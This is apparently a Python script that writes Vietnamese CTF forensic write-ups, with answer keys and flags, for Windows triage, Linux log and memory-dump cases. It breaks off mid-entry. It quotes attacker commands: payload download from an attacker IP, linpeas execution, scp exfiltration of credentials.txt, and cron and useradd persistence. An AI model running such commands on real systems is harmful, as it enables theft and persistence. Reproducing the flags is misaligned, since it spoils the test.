"""Điền nội dung writeup vào 3 template .md (thay phần từ '### Artifact' đến '---' của mỗi câu)."""
import re

WD = r'D:\for\OT\writeup'

def block(n, prefix, q):
    out = ['### Artifact / công cụ sử dụng', '']
    for a in q['art']:
        out.append('- Artifact: ' + a)
    for t in q['tool']:
        out.append('- Công cụ: ' + t)
    out += ['', '### Cách làm', '']
    for i, s in enumerate(q['steps'], 1):
        out.append('%d. %s' % (i, s))
    out.append('')
    for i, img in enumerate(q.get('img', []), 1):
        out.append('![Cách làm câu %d (%d)](images/%s)' % (n, i, img))
        out.append('')
    out += ['### Flag', '', '- **Flag:** `%s`' % q['flag'], '- **Flag lấy từ đâu:** ' + q['src']]
    for x in q.get('extra', []):
        out.append('- ' + x)
    out.append('')
    return '\n'.join(out)

def fill(fname, prefix, qs, summary, author_note=None):
    p = WD + '\\' + fname
    s = open(p, encoding='utf-8').read()
    for n, q in qs.items():
        h = s.index('## Câu %d — ' % n)
        a = s.index('### Artifact / công cụ sử dụng', h)
        b = s.index('\n---\n', a)
        s = s[:a] + block(n, prefix, q) + s[b:]
    k = s.index('## Tổng kết')
    s = s[:k] + '## Tổng kết\n\n' + summary.strip() + '\n'
    open(p, 'w', encoding='utf-8').write(s)
    print('filled', fname, len(qs))

# =====================================================================================
B67 = {
1: dict(art=['`C\\Windows\\System32\\config\\SYSTEM` → `ControlSet001\\Services\\Tcpip\\Parameters\\Interfaces\\{107c43db-19e3-4b4a-958b-ca4929ad600e}`'],
        tool=['Registry Explorer (mở hive SYSTEM offline); ảnh minh họa dùng script `reg.py` (thư viện regipy) cho cùng key'],
        steps=['Giải nén bản KAPE triage, mở hive `SYSTEM` bằng Registry Explorer (khi hỏi replay transaction log thì chọn Yes để hive sạch).',
               'Kiểm tra `Select\\Current` = 1 → ControlSet đang dùng là `ControlSet001`.',
               'Đi tới `ControlSet001\\Services\\Tcpip\\Parameters\\Interfaces`. Mỗi subkey GUID là một card mạng; card có `EnableDHCP=1` và giá trị `DhcpIPAddress` (LastWrite 2026-10-05) là card đang dùng.',
               '(Phụ) `ControlSet001\\Control\\ComputerName\\ComputerName` → tên máy `DESKTOP-5NMPEFL`.'],
        img=['b67_q01_solve1.png'],
        flag='192.168.220.131',
        src='Giá trị `DhcpIPAddress` trong subkey interface `{107c43db-…}`. Đây là IP mà DHCP cấp cho card mạng duy nhất đang hoạt động trên máy nạn nhân lúc xảy ra sự cố.'),
2: dict(art=['`C\\Windows\\System32\\config\\SAM` → `SAM\\Domains\\Account\\Users\\000003E9` (RID 1001 = user `revil`)'],
        tool=['Registry Explorer / RegRipper (plugin `samparse`); ảnh dùng `reg.py` (regipy)'],
        steps=['Mở hive `SAM`, vào `SAM\\Domains\\Account\\Users\\Names` → user `revil` có RID 0x3E9.',
               'Mở key `Users\\000003E9`. Tài khoản đăng nhập bằng Microsoft Account có thêm các giá trị `InternetUserName`, `InternetProviderGUID`, `GivenName`, `Surname`.',
               'Giá trị `InternetUserName` ở dạng REG_BINARY UTF‑16LE → decode ra địa chỉ email (RegRipper `samparse` cũng in dòng `Internet Name`).'],
        img=['b67_q02_solve1.png'],
        flag='revilsyndromex09@proton.me',
        src='`SAM\\…\\Users\\000003E9\\InternetUserName`. Đây là email của Microsoft Account mà user `revil` dùng để đăng nhập Windows.'),
3: dict(art=['`C\\Users\\revil\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\History` (SQLite), bảng `urls`'],
        tool=['DB Browser for SQLite; ảnh dùng script `edge.py` (sqlite3) để chuyển `last_visit_time` (WebKit time) sang UTC'],
        steps=['Copy file `History` của Edge ra ngoài và mở bằng DB Browser for SQLite.',
               'Chạy truy vấn `SELECT url,title,datetime(last_visit_time/1000000-11644473600,\'unixepoch\') FROM urls ORDER BY last_visit_time;`.',
               'Ngày 2026-10-05, lúc 09:41:17 user mở `http://libera.chat/`, rồi lúc 09:42:15 vào client web chat `https://web.libera.chat/` (Libera.Chat IRC). Ngay sau đó là các link Google Drive được gửi qua chat.'],
        img=['b67_q03_solve1.png'],
        flag='http://web.libera.chat/',
        src='Bảng `urls` trong Edge History: bản ghi `web.libera.chat` (title "Libera.Chat"), là trang web chat duy nhất user truy cập ngay trước khi tải file độc hại.',
        extra=['Ghi chú: định dạng đề `http://xxxxxxx.xxxxxx/` chỉ mang tính tượng trưng. Nếu hệ thống không nhận thì thử `http://libera.chat/` (trang chủ được truy cập trước đó 1 phút).']),
4: dict(art=['Edge `History` → bảng `downloads` (+ `downloads_url_chains`)', '`Users\\revil\\Downloads\\IT-security.rar:Zone.Identifier` (ZoneId=3, HostUrl Google Drive)'],
        tool=['DB Browser for SQLite; ảnh dùng `edge.py … downloads`'],
        steps=['Trong `History`, truy vấn bảng `downloads` (target_path, start_time, end_time, received_bytes, total_bytes, state, tab_url).',
               'Các bản tải ngày 2026-10-01 là sysmon và winrar (hoạt động bình thường). Bản ghi **id=6** ngày 2026-10-05 tải từ `drive.usercontent.google.com`, tức đúng link được gửi qua web chat ở Q3.',
               'Kiểm tra chéo: ADS `Zone.Identifier` của file có `ZoneId=3` (Internet) và HostUrl là Google Drive.'],
        img=['b67_q04_solve1.png'],
        flag='IT-security.rar',
        src='Cột `target_path` của bản ghi id=6 trong bảng `downloads`: `C:\\Users\\revil\\Downloads\\IT-security.rar`.'),
5: dict(art=['Edge `History` → `downloads.end_time` (id=6)', '`$Extend\\$UsnJrnl:$J` (xác nhận)'],
        tool=['DB Browser for SQLite (`edge.py`); MFTECmd cho `$J` + Timeline Explorer'],
        steps=['Trong bảng `downloads`, bản ghi id=6: `start_time` = 09:57:09, `end_time` = **09:57:19** (UTC), `state=1` (COMPLETE), `received_bytes = total_bytes = 68659669`, nghĩa là tải xong trọn vẹn.',
               'Đối chiếu bằng `$J`: lúc 09:57:10 file `Unconfirmed 903933.crdownload` được tạo, 09:57:14 đổi tên thành `IT-security.rar` (dữ liệu đã nhận đủ). Edge chỉ ghi `end_time` sau khi quét/đóng file, nên thời điểm "tải xuống thành công" theo trình duyệt là 09:57:19.'],
        img=['b67_q05_solve1.png', 'b67_q05_solve2.png'],
        flag='2026-10-05 09:57:19',
        src='Cột `end_time` (WebKit time → UTC) của bản ghi download id=6 trong Edge History.'),
6: dict(art=['Security.evtx (Event 4688, đã convert bằng EvtxECmd)', 'Prefetch `C\\Windows\\prefetch\\MSSECURITY.EXE-7C210137.pf`', 'Amcache.hve'],
        tool=['EvtxECmd + Timeline Explorer; PECmd'],
        steps=['`EvtxECmd.exe -d C\\Windows\\System32\\winevt\\logs --csv out` rồi lọc `EventId = 4688` (process creation). Sau khi giải nén IT-security.rar (WinRAR) có tiến trình `mssecurity.exe` do `explorer.exe` khởi chạy, tức là user double‑click.',
               '`PECmd.exe -d C\\Windows\\prefetch --csv out` → file `MSSECURITY.EXE-7C210137.pf`. Danh sách FilesLoaded chứa đường dẫn đầy đủ `\\USERS\\REVIL\\DOWNLOADS\\IT-SECURITY\\IT-SECURITY\\MSSECURITY.EXE`.',
               'Amcache cũng ghi cùng đường dẫn (xem Q7).'],
        img=['b67_q06_solve1.png', 'b67_q06_solve2.png'],
        flag='C:\\Users\\revil\\Downloads\\IT-security\\IT-security\\mssecurity.exe',
        src='Trường `NewProcessName` của Event 4688 (Security.evtx) lúc 10:11:49, khớp với đường dẫn trong FilesLoaded của prefetch MSSECURITY.EXE.'),
7: dict(art=['`C\\Windows\\AppCompat\\Programs\\Amcache.hve` → `Root\\InventoryApplicationFile`'],
        tool=['AmcacheParser (`AmcacheParser.exe -f Amcache.hve -i --csv out`) + Timeline Explorer'],
        steps=['Chạy AmcacheParser trên `Amcache.hve`. File không thuộc chương trình cài đặt nên nằm ở `*_Amcache_UnassociatedFileEntries.csv`.',
               'Lọc `Name = mssecurity.exe`. Cột `SHA1` là SHA1 của file (Amcache lưu dạng `0000` + SHA1, AmcacheParser đã bỏ tiền tố), `FullPath` khớp Q6.'],
        img=['b67_q07_solve1.png'],
        flag='89d43b0ea91f0f48de102a4db345478213879db1',
        src='Cột `SHA1` của dòng `mssecurity.exe` trong Amcache_UnassociatedFileEntries (key time 2026-10-05 10:11:50).',
        extra=['Ghi chú: file gốc đã bị xóa khỏi triage (bị chuyển vào $Recycle.Bin), nên không tự tính hash được và Amcache là nguồn duy nhất.']),
8: dict(art=['Security.evtx Event 4688, các trường `TokenElevationType`, `MandatoryLabel`'],
        tool=['EvtxECmd (đọc cột `Payload` raw JSON) + PowerShell'],
        steps=['Lọc 4688 của `mssecurity.exe`. Ngay trước mỗi lần chạy (10:11:43, 10:12:06, 10:15:42) đều có `consent.exe`, tức là hộp thoại UAC hiện lên và user bấm **Yes**.',
               'Trong payload: `TokenElevationType = %%1937` (*TokenElevationTypeFull*: token admin đầy đủ đã elevate) và `MandatoryLabel = S-1-16-12288` (*High Integrity*).',
               'Tiến trình con `cmd.exe` mà mssecurity sinh ra sau đó chạy dưới SYSTEM. Kết luận: chương trình được chạy với quyền **Administrator**.'],
        img=['b67_q08_solve1.png'],
        flag='Administrator',
        src='4688 của mssecurity.exe: `%%1937` (Type 2, Full token) + `S-1-16-12288` (High Mandatory Level) = chạy với quyền quản trị (Run as administrator / elevated).'),
9: dict(art=['Prefetch `MSSECURITY.EXE-7C210137.pf`', 'Amcache key time', 'Security 4688'],
        tool=['PECmd + Timeline Explorer'],
        steps=['PECmd cho `RunCount = 3`, `LastRun` = 10:15:44, `PreviousRun0` = 10:12:08, `PreviousRun1` = **10:11:50**. Với 3 lần chạy thì lần đầu tiên là `PreviousRun1`.',
               'Đối chiếu: Amcache `FileKeyLastWriteTimestamp` = 10:11:50; Event 4688 đầu tiên của mssecurity.exe lúc 10:11:49.96 (prefetch ghi muộn hơn vài ms, làm tròn 10:11:50).'],
        img=['b67_q09_solve1.png'],
        flag='2026-10-05 10:11:50',
        src='`PreviousRun1` (lần chạy cũ nhất trong 3 lần) của prefetch MSSECURITY.EXE, khớp Amcache.',
        extra=['Nếu không được chấp nhận thì thử `2026-10-05 10:11:49` (thời gian Event 4688).']),
10: dict(art=['`C\\Windows\\System32\\sru\\SRUDB.dat` (+ hive SOFTWARE để map tên)', 'Bảng Network Usage `{973F5D5C-1D90-4944-BE8E-24B94231A174}`'],
         tool=['SrumECmd (`SrumECmd.exe -d C --csv out`) + Timeline Explorer'],
         steps=['Chạy SrumECmd trên thư mục triage. Mở `*_SrumECmd_NetworkUsages_Output.csv`.',
                'Lọc `ExeInfo` chứa `mssecurity.exe` → chỉ có 1 bản ghi (user revil), `BytesReceived = 62021`, `BytesSent = 49943`.'],
         img=['b67_q10_solve1.png'],
         flag='49943',
         src='Cột `BytesSent` trong SRUM NetworkUsages của `\\device\\harddiskvolume3\\users\\revil\\downloads\\it-security\\it-security\\mssecurity.exe`.'),
11: dict(art=['Prefetch `SDELETE64.EXE-*.pf`', 'Security 4688', '`$UsnJrnl:$J`'],
         tool=['PECmd, EvtxECmd, MFTECmd (`MFTECmd.exe -f $J -m $MFT --csv out`)'],
         steps=['Trong prefetch/4688 có `C:\\Users\\revil\\Downloads\\xgame\\sdelete64.exe` (Sysinternals SDelete), chạy 5 lần từ 10:52:58 đến 11:00:46 bởi PowerShell của attacker.',
                'Dấu vết đặc trưng của SDelete trong `$J`: file bị `DataOverwrite` (ghi đè nội dung), sau đó bị đổi tên 26 lần `AAAAAAAAAAA.AAA` → … → `ZZZZZZZZZZZ.ZZZ`, rồi `FileDelete`. Ví dụ IT-security.rar (entry 114008) bị xóa lúc 10:53:31.'],
         img=['b67_q11_solve1.png', 'b67_q11_solve2.png'],
         flag='sdelete64',
         src='Tên executable trong prefetch `SDELETE64.EXE` / 4688 `…\\xgame\\sdelete64.exe`. Chuỗi rename A→Z trong $J xác nhận đây là công cụ xóa an toàn đã được dùng.'),
12: dict(art=['`$MFT` entry 302040 (`mssecurity.exe`, đã bị chuyển vào `$Recycle.Bin\\…\\$RTKD1LX\\IT-security`)', '`$J` (BasicInfoChange)'],
         tool=['MFTECmd (`MFTECmd.exe -f $MFT --csv out`) + Timeline Explorer'],
         steps=['Parse `$MFT` và lọc `FileName = mssecurity.exe`.',
                'So sánh `Created0x10` ($STANDARD_INFORMATION) với `Created0x30` ($FILE_NAME): $SI = **2026-08-29 12:31:46.0000000**, $FN = 2026-10-05 10:06:26. Cột `SI<FN = True` và `uSecZeros = True` (phần thập phân giây bằng 0), là dấu hiệu điển hình của **timestomping** (T1070.006).',
                '`$J` ghi `BasicInfoChange` trên mssecurity.exe lúc 11:02:11, đúng lúc `Timer\\Tstomp.exe` chạy (Event 4688).'],
         img=['b67_q12_solve1.png', 'b67_q12_solve2.png'],
         flag='2026-08-29',
         src='Cột `Created0x10` (thời gian tạo trong $STANDARD_INFORMATION) của MFT entry 302040 đã bị Tstomp sửa thành 2026-08-29.'),
13: dict(art=['`$UsnJrnl:$J` (FileCreate trong `Users\\revil\\Downloads`)', 'Prefetch `WINRAR.EXE`'],
         tool=['MFTECmd + Timeline Explorer, PECmd'],
         steps=['Lọc `$J` theo `Extension = .rar` trong `.\\Users\\revil\\Downloads`, sắp xếp theo `UpdateTimestamp`.',
                'Sau IT-security.rar (09:57) là `it_tools_set.rar` (FileCreate 10:26:50) và `xgame.rar` (FileCreate 10:50:08).',
                'FilesLoaded của WINRAR.EXE cho thấy nội dung giải nén: it_tools_set.rar → `Timer\\Tstomp.exe`, `Timer\\Tview.exe`; xgame.rar → `xgame\\ccclean.ps1`, `sdelete*.exe`.'],
         img=['b67_q13_solve1.png', 'b67_q13_solve2.png'],
         flag='it_tools_set.rar, xgame.rar',
         src='Bản ghi `FileCreate` trong `$J` (cột Name + UpdateTimestamp), xếp theo thời gian.'),
14: dict(art=['`Microsoft-Windows-PowerShell%4Operational.evtx` (4100/4104)', '`Windows PowerShell.evtx` (400/403)'],
         tool=['EvtxECmd + Timeline Explorer'],
         steps=['Lọc các log PowerShell có chứa `ccclean`.',
                '10:54:15 – Event 4100: lỗi ExecutionPolicy khi chạy script.',
                '10:55:07 – Event 4104 (ScriptBlock): `powershell -ExecutionPolicy Bypass -File .\\xgame\\ccclean.ps1`; 10:55:08 Event 400 (engine start, HostApplication chứa ccclean.ps1).',
                '11:02:11 – Event 403 (engine stop) của đúng phiên này. Cùng giây đó PowerShell PID 0x10E0 (4320) sinh ra `Tstomp.exe` (Q15), nghĩa là script **chờ một khoảng thời gian cố định** (đợi mssecurity.exe thoát) rồi mới timestomp.'],
         img=['b67_q14_solve1.png'],
         flag='ccclean.ps1',
         src='Event 4104/400 (PowerShell) với `-File .\\xgame\\ccclean.ps1`. Script nằm trong xgame.rar và là tiến trình cha của lần chạy Tstomp thành công.'),
15: dict(art=['Security.evtx Event 4688 (trường `NewProcessId`, `ProcessId` trong payload)'],
         tool=['EvtxECmd + PowerShell (tính MD5)'],
         steps=['Hai file thực thi từ `it_tools_set.rar` là `Tview.exe` và `Tstomp.exe`. Lọc 4688 của `Downloads\\Timer\\T*.exe`.',
                'Lần chạy cuối cùng: **11:02:11 `Tstomp.exe`**, `NewProcessId = 0x5C0` = **1472**, `ProcessId` (creator, tức parent) = `0x10E0` = **4320** (PowerShell chạy ccclean.ps1).',
                '⚠️ EvtxECmd map nhãn cột ngược (cột "PID" = creator, "Parent PID" = new process), nên phải đọc tên trường trong payload gốc.',
                'Tính MD5 chuỗi `Tstomp.exe:1472:4320`: `[BitConverter]::ToString([Security.Cryptography.MD5]::Create().ComputeHash([Text.Encoding]::ASCII.GetBytes("Tstomp.exe:1472:4320")))`.'],
         img=['b67_q15_solve1.png'],
         flag='69fa93c28957439cfc05894912eca309',
         src='MD5("Tstomp.exe:1472:4320"), với 1472/4320 lấy từ NewProcessId/ProcessId của Event 4688 lúc 2026-10-05 11:02:11.'),
}

S67 = '''
| Thời gian (UTC, 2026-10-05) | Sự kiện | Nguồn |
|---|---|---|
| 09:41–09:42 | User `revil` (máy `DESKTOP-5NMPEFL`, IP 192.168.220.131) vào web chat `web.libera.chat` | Edge History |
| 09:57:09–09:57:19 | Tải `IT-security.rar` từ Google Drive (link nhận trong chat) | Edge downloads, $J, Zone.Identifier |
| 10:00:56 | Gỡ Sysmon | Event log / Prefetch |
| 10:05:13 | Xóa event log (`wevtutil`, Security 1102) | Security.evtx |
| 10:11:50 | Chạy `mssecurity.exe` lần đầu, quyền Administrator (UAC consent) | Prefetch, Amcache, 4688 |
| 10:19:03 | mssecurity → `cmd.exe` → `powershell` (PID 0x2430), attacker điều khiển máy; gửi ra 49943 bytes | 4688, SRUM |
| 10:26:50 | Tải `it_tools_set.rar` (Tview.exe, Tstomp.exe) | $J, WinRAR prefetch |
| 10:36–10:39 | Thử Tstomp nhiều lần (thất bại vì mssecurity.exe đang chạy) | 4688 |
| 10:50:08 | Tải `xgame.rar` (sdelete64.exe, ccclean.ps1) | $J |
| 10:52:58–11:00:46 | `sdelete64` xóa an toàn IT-security.rar… (rename AAAA→ZZZZ) | Prefetch, $J |
| 10:55:07 | `powershell -ExecutionPolicy Bypass -File .\\xgame\\ccclean.ps1` | PowerShell 4104/400 |
| 11:02:11 | ccclean.ps1 chạy `Tstomp.exe` (PID 1472, PPID 4320): sửa $SI Created của mssecurity.exe thành 2026-08-29 | 4688, $MFT, $J |
| 11:05–11:06 | Thu thập KAPE triage | — |

**Bảng flag**

| Câu | Flag |
|---|---|
| 1 | `192.168.220.131` |
| 2 | `revilsyndromex09@proton.me` |
| 3 | `http://web.libera.chat/` |
| 4 | `IT-security.rar` |
| 5 | `2026-10-05 09:57:19` |
| 6 | `C:\\Users\\revil\\Downloads\\IT-security\\IT-security\\mssecurity.exe` |
| 7 | `89d43b0ea91f0f48de102a4db345478213879db1` |
| 8 | `Administrator` |
| 9 | `2026-10-05 10:11:50` |
| 10 | `49943` |
| 11 | `sdelete64` |
| 12 | `2026-08-29` |
| 13 | `it_tools_set.rar, xgame.rar` |
| 14 | `ccclean.ps1` |
| 15 | `69fa93c28957439cfc05894912eca309` |

**Bài học:** dù Sysmon bị gỡ và Security log bị xóa, vẫn dựng lại được toàn bộ chuỗi tấn công nhờ các artifact "thụ động" mà attacker không xóa: Prefetch, Amcache, SRUM, $MFT/$UsnJrnl, Edge History và các event log còn lại (PowerShell, 4688 ghi sau khi xóa log).
'''

# =====================================================================================
U = 'uac-debian-linux-20261020061214'
B8 = {
1: dict(art=['`live_response/network/hostnamectl.txt`', '`[root]/etc/debian_version`, `[root]/etc/os-release`'],
        tool=['7-Zip/pyzipper (giải nén zip AES, mật khẩu trong đề), cat/grep'],
        steps=['Giải nén bản thu thập UAC. Thư mục `live_response` chứa output lệnh chạy trên máy sống, thư mục `[root]` là bản sao file hệ thống.',
               '`hostnamectl.txt`: `Operating System: Debian GNU/Linux 13 (trixie)`, hostname `debian`.',
               '`/etc/debian_version` = `13.7`.'],
        img=['b8_q01_solve1.png'],
        flag='Debian',
        src='Dòng `Operating System` trong `live_response/network/hostnamectl.txt` (khớp `/etc/os-release`, `/etc/debian_version`).'),
2: dict(art=['`[root]/var/log/auth.log`'],
        tool=['grep'],
        steps=['`grep -c "Failed password" auth.log` → **131** lần sai mật khẩu SSH cho user `kozy` từ `192.168.220.129`, nhiều cổng nguồn song song trong vài phút (≈05:31–05:38).',
               'Có cả thông báo `PAM 5 more authentication failures` / `maximum authentication attempts exceeded`. Đây là kiểu thử mật khẩu tự động (hydra…).',
               'Ngay sau loạt thất bại là `Accepted password` (Q3), tức brute force thành công.'],
        img=['b8_q02_solve1.png'],
        flag='Brute_Force',
        src='Hàng loạt dòng `sshd … Failed password for kozy from 192.168.220.129` trong auth.log (MITRE T1110 – Brute Force).'),
3: dict(art=['`[root]/var/log/auth.log` (dòng 399)'],
        tool=['grep -n "Accepted"'],
        steps=['`grep -n "Accepted" auth.log`. Dòng đầu tiên: `2026-10-20T05:38:03.xxxxxx-04:00 debian sshd[…]: Accepted password for kozy from 192.168.220.129 port 33050 ssh2`.',
               'Timestamp trong log là giờ địa phương của máy (UTC‑4), tương đương **09:38:03 UTC**.'],
        img=['b8_q03_solve1.png'],
        flag='2026-10-20 05:38:03',
        src='Dòng `Accepted password for kozy from 192.168.220.129` đầu tiên trong auth.log.',
        extra=['Nếu đề yêu cầu UTC thì đáp án là `2026-10-20 09:38:03`.']),
4: dict(art=['`[root]/var/log/auth.log`'],
        tool=['grep'],
        steps=['Toàn bộ các lần Failed/Accepted password đều nhắm vào user `kozy` (xem ảnh Q3, Q11).',
               'Sau khi login, `.bash_history` của `/home/kozy` chứa toàn bộ lệnh của attacker (Q10).'],
        img=['b8_q03_solve1.png'],
        flag='kozy',
        src='`Accepted password for **kozy** from 192.168.220.129` trong auth.log.'),
5: dict(art=['—'], tool=['—'],
        steps=['Câu này **không làm** theo yêu cầu đề (DESC-3).'],
        img=[], flag='(Không làm)', src='—'),
6: dict(art=['`[root]/etc/passwd`'],
        tool=['grep'],
        steps=['`grep ^kozy: /etc/passwd` → `kozy:x:1000:1000:…:/home/kozy:/bin/bash`. Trường thứ 3 là UID.',
               'auth.log cũng ghi `pam_unix(sshd:session): session opened for user kozy(uid=1000)`.'],
        img=['b8_q06_solve1.png'],
        flag='1000',
        src='Trường UID (cột 3) của dòng `kozy` trong `/etc/passwd`.'),
7: dict(art=['`[root]/var/log/auth.log` (sudo useradd)', '`[root]/var/spool/cron/crontabs/kozy`', '`/home/kozy/.bash_history`'],
        tool=['grep, cat'],
        steps=['Kỹ thuật 1: `sudo useradd -m -s /bin/bash fftp` + `sudo passwd fftp` (06:08:49), tạo tài khoản local mới để quay lại → **T1136.001** Create Account: Local Account.',
               'Kỹ thuật 2: `crontab -e` thêm dòng `0 * * * * /home/kozy/.clean/walk.log` (chạy mỗi giờ) → **T1053.003** Scheduled Task/Job: Cron.'],
        img=['b8_q07_solve1.png'],
        flag='T1136.001, T1053.003',
        src='auth.log (lệnh `useradd` + `new user: name=fftp`) và file crontab của kozy, map sang MITRE ATT&CK theo thứ tự thời gian thực hiện.'),
8: dict(art=['`[root]/var/log/auth.log`', '`[root]/etc/passwd`'],
        tool=['grep'],
        steps=['`grep useradd auth.log`: 06:08:49 `sudo … COMMAND=/usr/sbin/useradd -m -s /bin/bash fftp` → `useradd[78772]: new user: name=fftp, UID=1002, GID=1002, home=/home/fftp`.',
               '`/etc/passwd` có dòng `fftp:x:1002:1002`.'],
        img=['b8_q08_solve1.png'],
        flag='fftp',
        src='Dòng `new user: name=fftp` trong auth.log.'),
9: dict(art=['`[root]/var/spool/cron/crontabs/kozy`', '`bodyfile/bodyfile.txt`', '`.bash_history`'],
        tool=['cat, grep'],
        steps=['File crontab của kozy chứa `0 * * * * /home/kozy/.clean/walk.log >/dev/null 2>&1`.',
               'Theo `.bash_history`: attacker `wget http://192.168.220.129:9090/walk.log` → `mkdir .clean` → `mv walk.log .clean` → `sudo chmod a+x /home/kozy/.clean/walk.log` → `crontab -e`.',
               'bodyfile xác nhận file tồn tại: `/home/kozy/.clean/walk.log`, quyền `-rwxrwxr-x`, ~6.4 MB.'],
        img=['b8_q09_solve1.png'],
        flag='/home/kozy/.clean/walk.log',
        src='Lệnh được cron thực thi trong `/var/spool/cron/crontabs/kozy`.'),
10: dict(art=['`[root]/home/kozy/.bash_history`'],
         tool=['cat -n'],
         steps=['Đọc `.bash_history` của kozy: dòng 3–5 `wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh`, `chmod +x linpeas.sh`, `./linpeas.sh`.',
                'linPEAS là script quét/enumerate hệ thống để tìm hướng leo thang đặc quyền.'],
         img=['b8_q10_solve1.png'],
         flag='linpeas.sh',
         src='Dòng 3 trong `.bash_history` (lệnh `wget …/linpeas.sh`).'),
11: dict(art=['`[root]/var/log/auth.log`', '`.bash_history`'],
         tool=['grep | sort | uniq -c'],
         steps=['Thống kê IP nguồn trong các dòng Failed/Accepted password: chỉ có duy nhất `192.168.220.129`.',
                'IP này cũng là server tải `walk.log` (`:9090`) và đích nhận `scp` (Q12).'],
         img=['b8_q11_solve1.png', 'b8_q10_solve1.png'],
         flag='192.168.220.129',
         src='Trường `from <IP>` trong auth.log (brute force + login), khớp với IP trong .bash_history.'),
12: dict(art=['`[root]/home/kozy/.bash_history`', '`bodyfile/bodyfile.txt`'],
         tool=['grep'],
         steps=['`grep scp .bash_history` → dòng 20: `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/`, gửi file `credentials.txt` về máy Kali của attacker qua SSH (T1048 Exfiltration).'],
         img=['b8_q12_solve1.png'],
         flag='scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/',
         src='Dòng 20 trong `/home/kozy/.bash_history`.'),
}

S8 = '''
| Thời gian (log, UTC‑4, 2026-10-20) | Sự kiện | Nguồn |
|---|---|---|
| ~05:31–05:38 | SSH brute force 131 lần vào user `kozy` từ 192.168.220.129 | auth.log |
| 05:38:03 | Đăng nhập SSH thành công `kozy` (UID 1000) | auth.log |
| sau đó | `id`, `whoami`, tải + chạy `linpeas.sh` | .bash_history |
| 06:08:49 | `sudo useradd -m -s /bin/bash fftp` + `passwd fftp` (T1136.001) | auth.log |
| ~06:10 | Tải `walk.log` từ `192.168.220.129:9090`, giấu vào `~/.clean/`, `chmod a+x`, thêm cron mỗi giờ (T1053.003) | .bash_history, crontab, bodyfile |
| sau đó | `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/` (exfiltration) | .bash_history |
| 06:12 | Thu thập UAC | tên file triage |

**Bảng flag**

| Câu | Flag |
|---|---|
| 1 | `Debian` |
| 2 | `Brute_Force` |
| 3 | `2026-10-20 05:38:03` (UTC: `09:38:03`) |
| 4 | `kozy` |
| 5 | _(không làm)_ |
| 6 | `1000` |
| 7 | `T1136.001, T1053.003` |
| 8 | `fftp` |
| 9 | `/home/kozy/.clean/walk.log` |
| 10 | `linpeas.sh` |
| 11 | `192.168.220.129` |
| 12 | `scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/` |
'''

# =====================================================================================
B9 = {
1: dict(art=['`myimage.raw` (memory dump)'],
        tool=['Volatility 3 (2.28.2): `vol -f myimage.raw windows.info`'],
        steps=['Chạy `windows.info`. Trường `SystemTime` là thời gian hệ thống tại thời điểm chụp RAM.',
               'Đối chiếu `windows.pslist`: tiến trình `winpmem_mini_x64` (công cụ dump RAM) được tạo đúng lúc 11:29:59.'],
        img=['b9_q01_solve1.png'],
        flag='2026-10-30 11:29:59',
        src='Trường `SystemTime` trong output `windows.info` (đọc từ KUSER_SHARED_DATA).'),
2: dict(art=['Biến môi trường của tiến trình trong RAM'],
        tool=['`vol -f myimage.raw windows.envars --pid 648` (hoặc `windows.registry.printkey` key `ComputerName`)'],
        steps=['Chạy `windows.envars` cho một tiến trình hệ thống (ví dụ PID 648) và tìm biến `COMPUTERNAME`.'],
        img=['b9_q02_solve1.png'],
        flag='DESKTOP-S2PQN78',
        src='Biến `COMPUTERNAME` trong `windows.envars`.'),
3: dict(art=['Bảng kết nối mạng trong RAM'],
        tool=['`vol -f myimage.raw windows.netscan`'],
        steps=['Chạy `windows.netscan`, tìm kết nối ra ngoài bất thường. Phần lớn là 443 (HTTPS) của OneDrive/Edge.',
               '`OneDrive.exe` PID 5152 có kết nối tới **192.168.145.128:4446** (cổng không chuẩn, IP nội bộ), ESTABLISHED lúc 11:27:30, kèm một lần CLOSED lúc 11:27:08 (thử kết nối trước đó).'],
        img=['b9_q03_solve1.png'],
        flag='192.168.145.128:4446',
        src='Dòng `ForeignAddr/ForeignPort` của kết nối ESTABLISHED do OneDrive.exe (5152) mở, trong `windows.netscan`.'),
4: dict(art=['netscan + pstree'],
        tool=['`windows.netscan`, `windows.pstree`'],
        steps=['Tiến trình sở hữu kết nối C2 ở Q3 là PID **5152**.',
               'pstree: 5152 có con là `cmd.exe` (6736). Một tiến trình OneDrive bình thường không bao giờ sinh shell, nên đây là tiến trình đáng ngờ.'],
        img=['b9_q04_solve1.png', 'b9_q03_solve1.png'],
        flag='5152',
        src='Cột PID của kết nối tới 192.168.145.128:4446.'),
5: dict(art=['Process list'],
        tool=['`windows.pstree`, `windows.cmdline`'],
        steps=['PID 5152 = `OneDrive.exe`, parent là `svchost.exe -k netsvcs` (456, Task Scheduler), command line `"C:/Users/revil/AppData/Local/Microsoft/OneDrive\\OneDrive.exe" /background`.',
               'Bản thân OneDrive.exe là file thật của Microsoft, nhưng đã nạp DLL giả (Q8).'],
        img=['b9_q04_solve1.png', 'b9_q04_solve2.png'],
        flag='OneDrive.exe',
        src='Cột `ImageFileName` của PID 5152.'),
6: dict(art=['EPROCESS.CreateTime'],
        tool=['`windows.pstree` / `windows.pslist`'],
        steps=['Đọc cột `CreateTime` của PID 5152 trong pstree/pslist: `2026-10-30 11:24:49 UTC`.'],
        img=['b9_q04_solve1.png'],
        flag='2026-10-30 11:24:49',
        src='Cột `CreateTime` của OneDrive.exe (5152).'),
7: dict(art=['Cây tiến trình'],
        tool=['`windows.pstree`'],
        steps=['Trong pstree, dưới 5152 có `cmd.exe` **PID 6736** (PPID 5152) tạo lúc 11:27:30, trùng giây với kết nối :4446 ESTABLISHED, tức là reverse shell. cmd.exe này có `conhost.exe` 2264.'],
        img=['b9_q04_solve1.png'],
        flag='6736',
        src='Dòng `cmd.exe` có PPID = 5152 trong `windows.pstree`.'),
8: dict(art=['DLL list của PID 5152', 'VERSION.dll dump từ RAM'],
        tool=['`windows.dlllist --pid 5152`, `windows.dumpfiles`, `strings`'],
        steps=['`dlllist`: OneDrive.exe nạp `C:\\Users\\revil\\AppData\\Local\\Microsoft\\OneDrive\\VERSION.dll` (nằm cạnh exe) **và** `C:\\Windows\\System32\\version.dll` bản thật. Do thứ tự tìm DLL, bản trong thư mục ứng dụng được nạp trước.',
